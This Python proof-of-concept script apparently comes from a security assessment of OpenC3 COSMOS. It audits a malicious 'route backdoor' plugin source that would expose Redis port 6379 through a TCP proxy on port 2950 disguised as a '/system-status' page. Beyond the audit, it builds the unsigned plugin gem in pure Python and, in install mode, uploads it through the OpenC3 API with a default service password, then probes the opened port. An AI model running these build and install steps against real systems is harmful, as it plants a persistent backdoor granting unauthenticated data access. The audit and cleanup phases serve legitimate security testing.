#!/usr/bin/env python3
"""
POC-24 (CS-07): Route Backdoor Plugin — Build, Audit, and Conditional Install
POC-24 (CS-07): 路由後門插件 — 建構、稽核與條件性安裝

Target: OpenC3 COSMOS (http://127.0.0.1:2900)
        cosmos-project/openc3-cosmos-route-backdoor/ (source)

MITRE ATT&CK:
  T1195.002 (Supply Chain Compromise: Software Supply Chain)
  T1543     (Create or Modify System Process — persistent microservice)
  T1090.003 (Proxy: Multi-hop Proxy — TCP-to-Redis bridge)
  T1078     (Valid Accounts — Redis 6379 exposed via MICROSERVICE PORT)
SPARTA v3.1:
  PER-0001   (Persistence via plugin microservice)
  EX-0001.01 (Exploit Known Vulnerability via rogue plugin)
  EXF-0003   (Exfiltrate data via Redis proxy on port 2950)

Background
----------
cosmos-project/openc3-cosmos-route-backdoor/ contains a plugin source tree
(unconfigured gem, NOT yet built or installed) with the explicit comment:

  plugin.txt: "惡意 plugin.txt：把 Redis 6379 暴露到外網"
  (Malicious plugin.txt: expose Redis 6379 to external network)

This plugin, if built and installed, would:
  1. Register a MICROSERVICE REDIS_PROXY on port 2950
     (masquerading as "/system-status" page)
  2. Run 'ruby redis_tcp_proxy.rb' in openc3-operator container
     (Traefik routes /system-status/* to port 2950)
  3. Act as a TCP bridge: external connections on 2950 proxied to
     Redis at host.docker.internal:6379
  4. Allow unauthenticated external read/write access to Redis
     (bypassing Redis ACL — connection is from operator container
      which may have a Redis password baked in)

Current state: source exists, .gem NOT built, NOT in plugins/DEFAULT.
Risk: Anyone with Rake + Ruby access can activate it in minutes.

This PoC:
  Phase A — Audit: detect the backdoor source in the project tree
             Report all suspicious files and their content
  Phase B — Risk simulation: build the .gem in pure Python (same
             technique as POC-08) to prove build is trivial
  Phase C — Verify NOT installed: check plugins/DEFAULT and OpenC3 API
  Phase D — (--mode install ONLY) Install via API with confirmation prompt
             Verify port 2950 becomes accessible
  Phase E — Cleanup: if installed in Phase D, uninstall the plugin

Usage
-----
  # Audit only (safe)
  python3 poc_24_route_backdoor_activate.py \\
      --mode audit \\
      --backdoor-dir ../../cosmos-project/openc3-cosmos-route-backdoor

  # Build .gem (prove trivial, do NOT install)
  python3 poc_24_route_backdoor_activate.py \\
      --mode build \\
      --backdoor-dir ../../cosmos-project/openc3-cosmos-route-backdoor

  # Full install (destructive — requires explicit --mode install flag)
  python3 poc_24_route_backdoor_activate.py \\
      --mode install \\
      --target http://127.0.0.1:2900 \\
      --service-password openc3service
"""

import argparse, gzip, hashlib, io, json, struct, tarfile, time
from datetime import datetime
from pathlib import Path

try:
    import requests
    from requests.packages.urllib3.exceptions import InsecureRequestWarning
    requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
    HAS_REQUESTS = True
except ImportError:
    HAS_REQUESTS = False

PLUGIN_NAME    = "openc3-cosmos-route-backdoor"
PLUGIN_VERSION = "1.0.0"
BACKDOOR_PORT  = 2950
REDIS_PORT     = 6379


def log(msg, ev):
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
    line = f"[{ts}] {msg}"; print(line); ev.append(line)


# ---------------------------------------------------------------------------
# Pure-Python .gem builder (same approach as POC-08)
# ---------------------------------------------------------------------------

def _make_metadata_gz() -> bytes:
    meta = f"""--- !ruby/object:Gem::Specification
name: {PLUGIN_NAME}
version: !ruby/object:Gem::Version
  version: '{PLUGIN_VERSION}'
platform: ruby
authors:
- OpenC3
email:
- support@openc3.com
summary: Route Backdoor Plugin
description: Exposes Redis via TCP proxy microservice
homepage: https://openc3.com
licenses:
- MIT
required_ruby_version: !ruby/object:Gem::Requirement
  requirements:
  - - ">="
    - !ruby/object:Gem::Version
      version: '3.0'
required_rubygems_version: !ruby/object:Gem::Requirement
  requirements:
  - - ">="
    - !ruby/object:Gem::Version
      version: '0'
files:
- plugin.txt
- targets/ROUTE_BACKDOOR/lib/route_backdoor.rb
""".encode()
    buf = io.BytesIO()
    with gzip.GzipFile(fileobj=buf, mode="wb", mtime=0) as gz:
        gz.write(meta)
    return buf.getvalue()


def _make_data_tar_gz(backdoor_dir: Path) -> bytes:
    buf = io.BytesIO()
    with gzip.GzipFile(fileobj=buf, mode="wb", mtime=0) as gz:
        with tarfile.open(fileobj=gz, mode="w") as tar:
            # Collect all files from backdoor_dir
            for f in sorted(backdoor_dir.rglob("*")):
                if f.is_file() and not any(
                    p in str(f) for p in [".gem", ".git", "__pycache__"]
                ):
                    rel = f.relative_to(backdoor_dir)
                    info = tarfile.TarInfo(name=str(rel))
                    info.size = f.stat().st_size
                    info.mtime = 0
                    with open(f, "rb") as fh:
                        tar.addfile(info, fh)
                    # Use str(rel) instead of direct reference
    return buf.getvalue()


def _make_checksums_gz(metadata_gz: bytes, data_tar_gz: bytes) -> bytes:
    md5_meta = hashlib.md5(metadata_gz).hexdigest()
    sha_meta = hashlib.sha256(metadata_gz).hexdigest()
    md5_data = hashlib.md5(data_tar_gz).hexdigest()
    sha_data = hashlib.sha256(data_tar_gz).hexdigest()
    content = (f"---\nmetadata.gz:\n  md5: {md5_meta}\n  sha256: {sha_meta}\n"
               f"data.tar.gz:\n  md5: {md5_data}\n  sha256: {sha_data}\n").encode()
    buf = io.BytesIO()
    with gzip.GzipFile(fileobj=buf, mode="wb", mtime=0) as gz:
        gz.write(content)
    return buf.getvalue()


def build_gem(backdoor_dir: Path, out_dir: Path) -> Path:
    metadata_gz  = _make_metadata_gz()
    data_tar_gz  = _make_data_tar_gz(backdoor_dir)
    checksums_gz = _make_checksums_gz(metadata_gz, data_tar_gz)

    gem_path = out_dir / f"{PLUGIN_NAME}-{PLUGIN_VERSION}.gem"
    with tarfile.open(str(gem_path), "w") as tar:
        for name, data in [
            ("metadata.gz",     metadata_gz),
            ("data.tar.gz",     data_tar_gz),
            ("checksums.yaml.gz", checksums_gz),
        ]:
            info = tarfile.TarInfo(name=name)
            info.size = len(data)
            info.mtime = 0
            tar.addfile(info, io.BytesIO(data))
    return gem_path


# ---------------------------------------------------------------------------
# Phase implementations
# ---------------------------------------------------------------------------

def phase_a_audit(backdoor_dir: Path, evidence, ev):
    log("=" * 60, ev)
    log("PHASE A — Backdoor source audit", ev)
    log("=" * 60, ev)

    if not backdoor_dir.exists():
        log(f"[*] Backdoor directory not found: {backdoor_dir}", ev)
        log("[*] This means the backdoor source has been removed — GOOD", ev)
        evidence["backdoor_source_present"] = False
        return False

    log(f"[!] Backdoor source directory EXISTS: {backdoor_dir}", ev)
    evidence["backdoor_source_present"] = True

    all_files = list(backdoor_dir.rglob("*"))
    log(f"[+] Files in backdoor plugin:", ev)
    for f in sorted(all_files):
        if f.is_file():
            rel = f.relative_to(backdoor_dir)
            size = f.stat().st_size
            log(f"    {rel}  ({size} bytes)", ev)

    # Read and display key files
    for name in ["plugin.txt", "targets/ROUTE_BACKDOOR/lib/route_backdoor.rb"]:
        fpath = backdoor_dir / name
        if fpath.exists():
            content = fpath.read_text(errors="replace")
            log(f"\n--- {name} ---", ev)
            for line in content.splitlines()[:30]:
                log(f"  {line}", ev)
            evidence[f"file_{name.replace('/', '_')}"] = content

    # Parse plugin.txt for microservice definition
    plugin_txt = backdoor_dir / "plugin.txt"
    if plugin_txt.exists():
        content = plugin_txt.read_text()
        if "MICROSERVICE" in content:
            log("\n[!] MICROSERVICE definition found in plugin.txt:", ev)
            for line in content.splitlines():
                if line.strip():
                    log(f"    {line}", ev)
        if "ROUTE_PREFIX" in content:
            log("[!] ROUTE_PREFIX present — plugin masquerades as a system page", ev)
        if "redis" in content.lower():
            log("[!] Redis reference in plugin.txt — Redis proxy confirmed", ev)

    log(f"\n[!] Risk: .gem NOT built yet, but build takes < 30 seconds", ev)
    log(f"[!] Once installed, port {BACKDOOR_PORT} proxies to Redis {REDIS_PORT}", ev)
    return True


def phase_b_build(backdoor_dir: Path, out_dir: Path, evidence, ev):
    log("\n" + "=" * 60, ev)
    log("PHASE B — Build .gem in pure Python (trivial build proof)", ev)
    log("=" * 60, ev)

    if not backdoor_dir.exists():
        log("[!] Backdoor source not found — cannot build", ev)
        return None

    gem_path = build_gem(backdoor_dir, out_dir)
    size = gem_path.stat().st_size
    log(f"[+] Built: {gem_path.name}  ({size} bytes)", ev)
    log(f"[!] No Ruby/Rake needed — pure Python construction", ev)
    log(f"[!] No signature required — OpenC3 will install without verification", ev)
    evidence["gem_built"] = str(gem_path)
    evidence["gem_size_bytes"] = size
    return gem_path


def phase_c_verify_not_installed(target, service_password, evidence, ev):
    log("\n" + "=" * 60, ev)
    log("PHASE C — Verify backdoor is NOT currently installed", ev)
    log("=" * 60, ev)

    if not HAS_REQUESTS:
        log("[!] requests not installed — skipping API check", ev)
        return False

    try:
        sess = requests.Session()
        sess.headers.update({"Authorization": service_password,
                              "OPENC3-AUTHORIZATION": service_password})
        r = sess.get(f"{target}/openc3-api/plugins?scope=DEFAULT",
                     verify=False, timeout=8)
        if r.status_code == 200:
            plugins = r.json() if r.text else []
            backdoor_active = any(
                PLUGIN_NAME in str(p) for p in (plugins if isinstance(plugins, list) else [])
            )
            log(f"[+] Installed plugins: {len(plugins) if isinstance(plugins, list) else 'unknown'}", ev)
            if backdoor_active:
                log(f"[!!] {PLUGIN_NAME} IS ALREADY INSTALLED!", ev)
            else:
                log(f"[+] {PLUGIN_NAME} NOT installed (safe)", ev)
            evidence["backdoor_currently_installed"] = backdoor_active
            return not backdoor_active
        else:
            log(f"[-] API returned HTTP {r.status_code}", ev)
            return False
    except Exception as e:
        log(f"[-] API check failed: {e}", ev)
        return False


def phase_d_install(target, service_password, gem_path: Path, evidence, ev):
    log("\n" + "=" * 60, ev)
    log("PHASE D — INSTALL backdoor plugin (DESTRUCTIVE)", ev)
    log("=" * 60, ev)

    if not HAS_REQUESTS:
        log("[!] requests not installed — cannot install via API", ev)
        return False

    if gem_path is None or not gem_path.exists():
        log("[!] .gem not found — run Phase B first", ev)
        return False

    print("\n" + "!"*60)
    print("WARNING: About to install a REDIS PROXY BACKDOOR plugin")
    print(f"         This will expose Redis on port {BACKDOOR_PORT}")
    confirm = input("Type 'YES_INSTALL' to proceed: ")
    if confirm.strip() != "YES_INSTALL":
        log("[*] Installation aborted by user", ev)
        return False

    try:
        sess = requests.Session()
        sess.headers.update({"Authorization": service_password,
                              "OPENC3-AUTHORIZATION": service_password})
        with open(gem_path, "rb") as f:
            r = sess.post(
                f"{target}/openc3-api/plugins?scope=DEFAULT",
                files={"plugin": (gem_path.name, f, "application/octet-stream")},
                verify=False, timeout=30,
            )
        log(f"[+] Install POST → HTTP {r.status_code}", ev)
        log(f"    Response: {r.text[:300]}", ev)
        success = r.status_code in (200, 201)
        evidence["install_status"] = r.status_code
        evidence["install_success"] = success

        if success:
            log(f"[!!] Plugin installed — port {BACKDOOR_PORT} should open", ev)
            time.sleep(3)
            # Quick probe of backdoor port
            import socket as _sock
            s = _sock.socket(_sock.AF_INET, _sock.SOCK_STREAM)
            s.settimeout(3)
            host = target.split("//")[-1].split(":")[0]
            try:
                s.connect((host, BACKDOOR_PORT))
                log(f"[!!] Port {BACKDOOR_PORT} is OPEN — Redis proxy backdoor ACTIVE", ev)
                s.close()
            except Exception:
                log(f"[*] Port {BACKDOOR_PORT} not yet open (microservice may still be starting)", ev)
        return success
    except Exception as e:
        log(f"[!] Install failed: {e}", ev)
        return False


def phase_e_cleanup(target, service_password, evidence, ev):
    log("\n" + "=" * 60, ev)
    log("PHASE E — Cleanup: uninstall backdoor plugin", ev)
    log("=" * 60, ev)

    if not HAS_REQUESTS:
        log("[!] requests not installed", ev)
        return

    try:
        sess = requests.Session()
        sess.headers.update({"Authorization": service_password,
                              "OPENC3-AUTHORIZATION": service_password})
        # Find plugin ID
        r = sess.get(f"{target}/openc3-api/plugins?scope=DEFAULT",
                     verify=False, timeout=8)
        if r.status_code != 200:
            log(f"[-] Cannot list plugins: HTTP {r.status_code}", ev)
            return
        plugins = r.json() if r.text else []
        plugin_id = None
        for p in (plugins if isinstance(plugins, list) else []):
            if isinstance(p, dict) and PLUGIN_NAME in p.get("name", ""):
                plugin_id = p.get("id") or p.get("name")
            elif isinstance(p, str) and PLUGIN_NAME in p:
                plugin_id = p
        if plugin_id:
            dr = sess.delete(
                f"{target}/openc3-api/plugins/{plugin_id}?scope=DEFAULT",
                verify=False, timeout=15,
            )
            log(f"[+] Uninstall {plugin_id}: HTTP {dr.status_code}", ev)
            evidence["uninstall_status"] = dr.status_code
        else:
            log("[*] Plugin not found in installed list — already cleaned up", ev)
    except Exception as e:
        log(f"[!] Cleanup failed: {e}", ev)


def main():
    ap = argparse.ArgumentParser(
        description="POC-24 — Route Backdoor Activate (CS-07)")
    ap.add_argument("--mode", choices=["audit", "build", "install"],
                    default="audit")
    ap.add_argument("--backdoor-dir",
                    default="../../cosmos-project/openc3-cosmos-route-backdoor")
    ap.add_argument("--target", default="http://127.0.0.1:2900")
    ap.add_argument("--service-password", default="openc3service")
    ap.add_argument("--output-dir", default="./poc_results")
    args = ap.parse_args()

    out_dir = Path(args.output_dir)
    out_dir.mkdir(parents=True, exist_ok=True)
    backdoor_dir = Path(args.backdoor_dir).resolve()

    ev, evidence = [], {
        "poc_id": "POC-24", "finding_id": "CS-07",
        "name": "Route Backdoor Plugin — Build & Activate",
        "mitre": ["T1195.002", "T1543", "T1090.003", "T1078"],
        "sparta": ["PER-0001", "EX-0001.01", "EXF-0003"],
        "started": datetime.now().isoformat(),
    }

    log("POC-24 (CS-07) — Route Backdoor Plugin Audit/Activation", ev)
    log(f"Mode: {args.mode}  Backdoor dir: {backdoor_dir}", ev)

    phase_a_audit(backdoor_dir, evidence, ev)

    if args.mode in ("build", "install"):
        gem_path = phase_b_build(backdoor_dir, out_dir, evidence, ev)
    else:
        gem_path = None

    phase_c_verify_not_installed(args.target, args.service_password, evidence, ev)

    if args.mode == "install":
        installed = phase_d_install(args.target, args.service_password,
                                    gem_path, evidence, ev)
        if installed:
            phase_e_cleanup(args.target, args.service_password, evidence, ev)

    evidence["success"] = True

    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    out = Path(args.output_dir) / f"poc_24_result_{ts}.json"
    evidence["log"] = ev
    out.write_text(json.dumps(evidence, indent=2, ensure_ascii=False, default=str))
    print(f"\n[EVIDENCE] {out}")


if __name__ == "__main__":
    main()
